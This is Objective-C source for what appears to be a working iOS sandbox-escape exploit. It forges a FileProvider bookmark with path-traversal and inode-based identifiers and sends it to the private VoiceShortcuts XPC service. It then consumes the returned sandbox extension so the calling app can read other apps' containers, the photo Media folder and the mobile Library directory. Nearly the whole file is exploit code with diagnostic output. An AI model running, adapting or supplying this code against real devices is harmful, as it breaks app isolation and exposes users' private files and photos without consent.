//
//  blob_swap.m
//  blobswap
//
//  Created by ruter on 12.12.26.
//

#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <sys/mount.h>
#include <sys/syscall.h>
#include <limits.h>
#include <errno.h>
#include <string.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;
static NSData *g_carrier;

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

void bs_set_carrier(NSData *bm) {
    g_carrier = [bm copy];
}

static bool bs_connect(void) {
    if (g_proxy) {
        printf("(bs) reusing existing proxy\n");
        return true;
    }
    
    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        printf("(bs) protocol unavailable\n");
        return false;
    }
    
    // there has to be a better way to do this omfg
    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop
    
    if (!g_conn) {
        printf("(bs) could not create xpc conn\n");
        return false;
    }
    
    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{
        printf("(bs) xpc conn invalidated\n");
    };
    
    g_conn.interruptionHandler = ^{
        printf("(bs) xpc conn interrupted\n");
    };
    
    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        printf("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];
    
    printf("(bs) connected to VoiceShortcuts\n");
    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];
    
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            
            if (!ok) break;
            if (key == wanted) return off;
        }
        
        toc = next;
    }
    
    return UINT32_MAX;
}

static NSData *carrier(NSString **error, NSString **blob) {
    NSData *bookmark = g_carrier;

    if (!bookmark.length) {
        printf("(bs) local FileProvider carrier is not configured\n");
        if (error) *error = @"no saved local carrier bookmark";
        return nil;
    }

    printf("(bs) using saved local FileProvider carrier bookmark\n");
    
    BOOL ok = true;
    uint32_t header = read32(bookmark, 12, &ok);
    uint32_t offset = key_off(bookmark, header, 0x2070);
    
    if (!ok || offset == UINT32_MAX) {
        printf("(bs) fpid record missing\n");
        if (error) *error = @"carrier has no fpid";
        
        return nil;
    }
    
    NSUInteger base = header + offset;
    uint32_t len = read32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) {
        printf("(bs) invalid fpid record\n");
        if (error) *error = @"invalid carrier id";
        
        return nil;
    }
    
    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) {
        printf("(bs) unexpected id %s\n", id_str.UTF8String);
        if (error) *error = @"unexpected carrier id";
        
        return nil;
    }
    
    if (blob) *blob = parts[1];
    printf("(bs) ready! (%lu bytes, len: %lu)\n", (unsigned long)bookmark.length, (unsigned long)[parts[1] length]);
    
    return bookmark;
}

static uint64_t inode_by_path(NSString *target) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0) {
        printf("(bs) statfs failed for the mobile data volume: %s\n", strerror(errno));
        return 0;
    }

    char resolved[PATH_MAX];
    const char *wanted = target.fileSystemRepresentation;
    if (!wanted) return 0;

    for (uint64_t ino = 1; ino <= 1200000; ino++) {
        memset(resolved, 0, sizeof(resolved));
        long length = syscall(SYS_fsgetpath, resolved, sizeof(resolved), &sfs.f_fsid, ino);
        if (length < 0) continue;
        
        resolved[sizeof(resolved) - 1] = '\0';
        if (strcmp(resolved, wanted) == 0) return ino;
    }

    return 0;
}

bool bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    
    if (!bs_connect()) return false;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";
    target = [target stringByStandardizingPath];
    if ([target hasPrefix:@"/var/"])
        target = [@"/private" stringByAppendingString:target];
    printf("(bs) normalized target=%s\n", target.fileSystemRepresentation);
    
    NSString *media = @"/private/var/mobile/Media";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *library = @"/private/var/mobile/Library";
    NSString *relative;
    NSString *provider = @"com.apple.mobileslideshow.PhotosFileProvider";
    NSString *item;
    
    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Media" stringByAppendingString:target.length > media.length ? [target substringFromIndex:media.length] : @""];
    } else if ([target hasPrefix:containers] &&
               (target.length == containers.length ||
                [target characterAtIndex:containers.length] == '/')) {
        relative = [target isEqualToString:containers]
            ? @"../../../../"
            : [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else if ([target isEqualToString:library] || [target hasPrefix:[library stringByAppendingString:@"/"]]) {
        uint64_t inode = inode_by_path(target);
        if (!inode) {
            printf("(bs) could not resolve Library target to an inode\n");
            return false;
        }
        
        provider = @"com.apple.FileProvider.LocalStorage";
        item = [NSString stringWithFormat:@"fid=%llu", inode];
    } else {
        printf("(bs) rejected target (outside Media/Containers/Library?)\n");
        return false;
    }

    if (!item) item = relative;

    int before = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s\n     readable=%s\n     relative=%s\n", target.UTF8String, before == 0 ? "true" : "false", relative.UTF8String);
    
    NSString *error;
    NSString *blob;
    NSData *valid_carrier = carrier(&error, &blob);
    if (!valid_carrier) {
        printf("(bs) carrier failed: %s\n", error.UTF8String);
        return false;
    }
    
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//%@", blob, provider, item];
    printf("(bs) forged fpid: %s\n", fpid.UTF8String);
    
    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(valid_carrier.bytes, valid_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        printf("(bs) forge failed :(\n");
        return false;
    }
    
    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);
    printf("(bs) forged bookmark size: %lu bytes\n", (unsigned long)forged.length);

    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);
    
    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];
    
    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        printf("(bs) resolve timed out\n");
        return false;
    }
    
    if (!wrapper) {
        printf("(bs) resolve returned no wrapper: %s\n", reply_err.localizedDescription.UTF8String);
        return false;
    }
    
    NSString *resolved;
    NSData *scope;
    
    id wrapper_obj = wrapper;
    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        scope = [wrapper_obj valueForKey:@"scope"];
    }
    
    @catch (NSException *x) {
        printf("(bs) wrapper inspection failed: %s\n", x.reason.UTF8String);
        return false;
    }
    
    printf("(bs) wrapper:\n     url=%s\n     scope=%lu\n", (resolved ?: @"(nil)").UTF8String, (unsigned long)scope.length);
    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        
        int64_t handle = sandbox_extension_consume(token.bytes);
        printf("(bs) consumed scope handle: %lld\n", handle);
    } else {
        printf("(bs) no scope returned\n");
    }
    
    int after = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s\n     resolved=%s\n     readable=%s\n", target.UTF8String, (resolved ?: @"?").UTF8String, after == 0 ? "true" : "false");
    return after == 0;
}
